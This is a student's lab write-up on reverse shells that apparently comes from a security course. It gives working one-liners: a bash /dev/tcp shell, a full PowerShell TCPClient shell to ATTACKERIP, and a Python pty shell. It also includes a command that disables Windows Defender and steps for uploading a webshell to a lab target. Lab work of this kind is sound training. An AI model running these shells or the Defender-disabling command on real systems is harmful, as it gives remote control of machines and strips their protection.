# Lab 8.2 Reverse Shells

Creating a reverse shell from rocky: 

`` /bin/bash -i >& /dev/tcp/10.0.17.39/4449 ->&1 ``

-The IP can be replaced with whatever the IP is of the machine you are coming in from

![image](https://user-images.githubusercontent.com/70865313/236590551-713add6c-be69-4f51-8d67-bdb3351b79eb.png)

Deliverable 1.  Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session.  Provide a screenshot showing the followed tcp stream, similar to the screenshot below.

![image](https://user-images.githubusercontent.com/70865313/236590600-5234c7d1-0bc1-4e28-a993-2c2aeefcb711.png)

Deliverable 2.  Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener.  You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script.  Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.


-Upload a reverse shell to pippin

![image](https://user-images.githubusercontent.com/70865313/236590634-dd54562e-c6c5-4aea-a506-720ec7ddd810.png)

- You can access it in the same way as the last one, except this time I used different ports because I was curious 

![image](https://user-images.githubusercontent.com/70865313/236590665-90fe5e30-1e86-457f-9b06-d1c741eaeb63.png)

## Windows Powershell Reverse Shell

- First you need to turn off windows defender which can be done with the powershell command: ``Set-MpPreference -DisableRealtimeMonitoring $true`` 

- Then you can run this command in a windows command prompt where ATTACKERIP = your non windows box IP and ATTACKER port = the port you want to use:

powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

![image](https://user-images.githubusercontent.com/70865313/236590765-2f832798-ca29-46d8-929f-9e1acbf02f8b.png)


Deliverable 4.  Hit the internet, see if you can create a python2,3 or php reverse shell on any of the linux targets.  Provide a screenshot similar to the one below as well as the full text of the command used and the results of the id command invoked on the rocky through the reverse shell.

![image](https://user-images.githubusercontent.com/70865313/236590808-364c77f1-c390-4621-8ea9-50a52ff30f55.png)

python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.39",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'